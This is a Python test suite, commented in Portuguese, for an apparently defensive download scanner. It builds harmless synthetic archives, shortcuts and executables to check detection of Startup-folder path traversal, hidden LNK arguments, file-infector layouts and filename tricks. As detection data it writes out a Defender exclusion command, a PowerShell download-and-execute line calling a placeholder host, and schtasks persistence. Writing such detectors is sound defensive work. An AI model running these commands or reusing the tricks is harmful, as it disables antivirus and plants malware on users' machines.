"""Anticorpos contra amostras SINTÉTICAS e inofensivas (nenhum malware real, nada é executado)."""
import struct
import tempfile
import unittest
import zipfile
from pathlib import Path

from nitroguard.core.alerts import CRITICAL, HIGH
from nitroguard.shields import antibodies as ab
from nitroguard.shields.downloads import analyze_download


def ids(findings):
    return {f["id"] for f in findings}


def make_zip(d, members, name="jogo.zip", encrypt_first=False):
    p = Path(d) / name
    with zipfile.ZipFile(p, "w") as z:
        for i, m in enumerate(members):
            z.writestr(zipfile.ZipInfo(m), b"conteudo inofensivo")
    if encrypt_first:  # zipfile não grava cifrado; marca o bit "encrypted" no diretório central
        raw = bytearray(p.read_bytes())
        cd = raw.find(b"PK\x01\x02")
        raw[cd + 8] |= 0x1
        p.write_bytes(bytes(raw))
    return p


def make_lnk(d, args, name="leia.lnk"):
    header = struct.pack("<I", 0x4C) + ab.LNK_CLSID + struct.pack("<I", 0x20 | 0x80) + b"\0" * 52
    data = header + struct.pack("<H", len(args)) + args.encode("utf-16-le")
    p = Path(d) / name
    p.write_bytes(data)
    return p


def make_pe(d, sections, entry, name="setup.exe", overlay=0):
    """PE mínimo só com cabeçalhos; não é executável de verdade."""
    pe_off = 0x80
    opt_size = 0xE0
    head = bytearray(0x400)
    head[0:2] = b"MZ"
    struct.pack_into("<I", head, 0x3C, pe_off)
    head[pe_off:pe_off + 4] = b"PE\0\0"
    struct.pack_into("<HH", head, pe_off + 4, 0x14C, len(sections))
    struct.pack_into("<H", head, pe_off + 20, opt_size)
    struct.pack_into("<I", head, pe_off + 24 + 16, entry)
    base = pe_off + 24 + opt_size
    end = 0x400
    for i, (nm, va, size, chars) in enumerate(sections):
        o = base + 40 * i
        head[o:o + 8] = nm.encode().ljust(8, b"\0")
        struct.pack_into("<IIII", head, o + 8, size, va, size, end)
        struct.pack_into("<I", head, o + 36, chars)
        end += size
    body = bytes(head) + b"\0" * (end - 0x400) + b"\0" * overlay
    p = Path(d) / name
    p.write_bytes(body)
    return p


CODE, DATA, WX = 0x60000020, 0xC0000040, 0xE0000020


class ZipAntibodyTests(unittest.TestCase):
    def test_clean_game_zip_has_no_findings(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_zip(d, ["Jogo/jogo.exe", "Jogo/steam_api64.dll", "Jogo/data/level1.pak", "LEIA-ME.txt"])
            self.assertEqual(ids(ab.inspect(p)), set())

    def test_path_traversal_like_cve_2025_8088(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_zip(d, ["doc.pdf", "../../AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/x.lnk"])
            f = ids(ab.inspect(p))
            self.assertIn("archive_path_traversal", f)
            self.assertIn("archive_startup", f)

    def test_absolute_and_drive_paths(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertIn("archive_path_traversal", ids(ab.inspect(make_zip(d, ["C:/Windows/x.dll"]))))

    def test_ads_in_member_name(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertIn("archive_ads", ids(ab.inspect(make_zip(d, ["leia.pdf:payload"]))))

    def test_nested_image_lnk_script_encrypted(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_zip(d, ["a/b.7z", "c.iso", "atalho.lnk", "run.vbs"], encrypt_first=True)
            f = ids(ab.inspect(p))
            self.assertTrue({"archive_nested", "archive_disk_image", "archive_lnk",
                             "archive_script", "archive_encrypted"} <= f)

    def test_sideload_only_next_to_exe(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertIn("archive_sideload", ids(ab.inspect(make_zip(d, ["Jogo/game.exe", "Jogo/version.dll"]))))
            self.assertNotIn("archive_sideload", ids(ab.inspect(make_zip(d, ["Jogo/game.exe", "Outros/version.dll"], "b.zip"))))

    def test_double_extension_inside_archive(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertIn("archive_double_extension", ids(ab.inspect(make_zip(d, ["filme.mp4.exe"]))))

    def test_corrupt_zip(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "x.zip"
            p.write_bytes(b"PK\x03\x04 lixo")
            self.assertIn("archive_unreadable", ids(ab.inspect(p)))


class NameAntibodyTests(unittest.TestCase):
    def test_rtlo_and_padding(self):
        self.assertIn("rtlo_name", ids(ab._name_tricks("foto\u202egpj.exe")))
        self.assertIn("padded_name", ids(ab._name_tricks("video.mp4" + " " * 30 + ".exe")))


class LnkAntibodyTests(unittest.TestCase):
    def test_hidden_padded_arguments_cve_2025_9491(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_lnk(d, " " * 300 + "/c powershell -w hidden calc")
            f = ids(ab.inspect(p))
            self.assertIn("lnk_hidden_args", f)
            self.assertIn("lnk_runs_interpreter", f)

    def test_plain_lnk_only_attention(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(ids(ab.inspect(make_lnk(d, "--fullscreen"))), {"lnk_present"})

    def test_malformed_lnk(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "x.lnk"
            p.write_bytes(b"nao sou atalho" * 10)
            self.assertIn("lnk_malformed", ids(ab.inspect(p)))


class PeAntibodyTests(unittest.TestCase):
    def test_normal_layout_is_quiet(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_pe(d, [(".text", 0x1000, 0x200, CODE), (".data", 0x2000, 0x200, DATA)], 0x1010)
            self.assertEqual(ids(ab.inspect(p)), set())

    def test_file_infector_layout(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_pe(d, [(".text", 0x1000, 0x200, CODE), (".data", 0x2000, 0x200, DATA),
                            (".xyz", 0x3000, 0x200, WX)], 0x3010)
            f = ids(ab.inspect(p))
            self.assertIn("pe_entry_last_section", f)
            self.assertIn("pe_wx_section", f)

    def test_entry_outside_sections(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_pe(d, [(".text", 0x1000, 0x200, CODE)], 0x9000)
            self.assertIn("pe_entry_outside", ids(ab.inspect(p)))

    def test_fake_exe(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "setup.exe"
            p.write_bytes(b"%PDF-1.7 nao sou programa")
            self.assertIn("pe_invalid", ids(ab.inspect(p)))

    def test_truncated_headers_do_not_crash(self):
        self.assertIsNone(ab.parse_pe(b"MZ" + b"\0" * 10))


class ScriptAntibodyTests(unittest.TestCase):
    def write(self, d, text, name="install.bat"):
        p = Path(d) / name
        p.write_text(text, encoding="utf-8")
        return p

    def test_defender_exclusion_is_critical(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, 'powershell -c "Add-MpPreference -ExclusionPath C:\\Games"')
            f = ab.inspect(p)
            self.assertIn("script_defender_exclusion", ids(f))
            self.assertTrue(any(x["level"] == CRITICAL for x in f))

    def test_loader_patterns(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "$x = (New-Object Net.WebClient).DownloadString('http://exemplo.invalid/a'); IEX $x\n"
                              "schtasks /create /tn up /tr x.exe", "a.ps1")
            self.assertTrue({"script_download_exec", "script_invoke_expression", "script_persistence_run"} <= ids(ab.inspect(p)))

    def test_harmless_script(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(ids(ab.inspect(self.write(d, "@echo off\necho Instalando\npause"))), set())


class DownloadIntegrationTests(unittest.TestCase):
    def test_antibody_alert_reaches_download_report(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_zip(d, ["../../Startup/x.exe"])
            rep = analyze_download(p, use_defender=False)
            self.assertTrue(any(a.code == "ab_archive_path_traversal" and a.level == CRITICAL for a in rep["alerts"]))

    def test_double_extension_not_duplicated(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "fotos.jpg.exe"
            p.write_bytes(b"MZ")
            rep = analyze_download(p, use_defender=False)
            codes = [a.code for a in rep["alerts"]]
            self.assertEqual(sum(c.endswith("double_extension") for c in codes), 1)
            self.assertTrue(any(a.level == HIGH for a in rep["alerts"]))


if __name__ == "__main__":
    unittest.main()


def vint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        out.append(b | (0x80 if n else 0))
        if not n:
            return bytes(out)


def rar5_block(htype, name=None, data=b"", hflags=0, extra_tail=b""):
    body = vint(htype)
    flags = hflags | (0x2 if data else 0)
    body += vint(flags)
    if data:
        body += vint(len(data))
    if name is not None:
        nm = name.encode()
        body += vint(0) + vint(len(data)) + vint(0) + vint(0) + vint(0) + vint(len(nm)) + nm + extra_tail
    return b"\0\0\0\0" + vint(len(body)) + body + data   # CRC ignorado pelo leitor


def make_rar(d, blocks, name="jogo.rar"):
    p = Path(d) / name
    p.write_bytes(ab.RAR5_SIG + rar5_block(1) + b"".join(blocks) + rar5_block(5))
    return p


class RarAntibodyTests(unittest.TestCase):
    """RAR5 montado à mão: valida o leitor de cabeçalhos, não o WinRAR real."""

    def test_clean_rar(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_rar(d, [rar5_block(2, "Jogo/jogo.exe", b"x" * 10), rar5_block(2, "Jogo/dados.pak", b"y")])
            self.assertEqual(ids(ab.inspect(p)), set())

    def test_traversal_name(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_rar(d, [rar5_block(2, "..\\..\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk")])
            f = ids(ab.inspect(p))
            self.assertIn("archive_path_traversal", f)
            self.assertIn("archive_startup", f)

    def test_ads_stream_with_traversal_like_cve_2025_8088(self):
        with tempfile.TemporaryDirectory() as d:
            stm = rar5_block(3, "STM", b"payload", extra_tail=b":..\\..\\Startup\\x.bat")
            p = make_rar(d, [rar5_block(2, "documento.pdf", b"%PDF"), stm])
            self.assertIn("archive_path_traversal", ids(ab.inspect(p)))

    def test_plain_ads_stream(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_rar(d, [rar5_block(2, "documento.pdf", b"%PDF"), rar5_block(3, "STM", b"z", extra_tail=b":dados")])
            self.assertIn("archive_ads", ids(ab.inspect(p)))

    def test_encrypted_headers(self):
        with tempfile.TemporaryDirectory() as d:
            p = make_rar(d, [rar5_block(4)])
            self.assertIn("archive_encrypted", ids(ab.inspect(p)))

    def test_rar4_and_garbage(self):
        with tempfile.TemporaryDirectory() as d:
            p4 = Path(d) / "a.rar"
            p4.write_bytes(ab.RAR4_SIG + b"\0" * 20)
            self.assertIn("rar_old_format", ids(ab.inspect(p4)))
            pg = Path(d) / "b.rar"
            pg.write_bytes(b"isto nao e rar")
            self.assertIn("archive_unreadable", ids(ab.inspect(pg)))

    def test_truncated_rar_does_not_crash(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "t.rar"
            p.write_bytes(ab.RAR5_SIG + b"\0\0\0\0\xff\xff")
            ab.inspect(p)
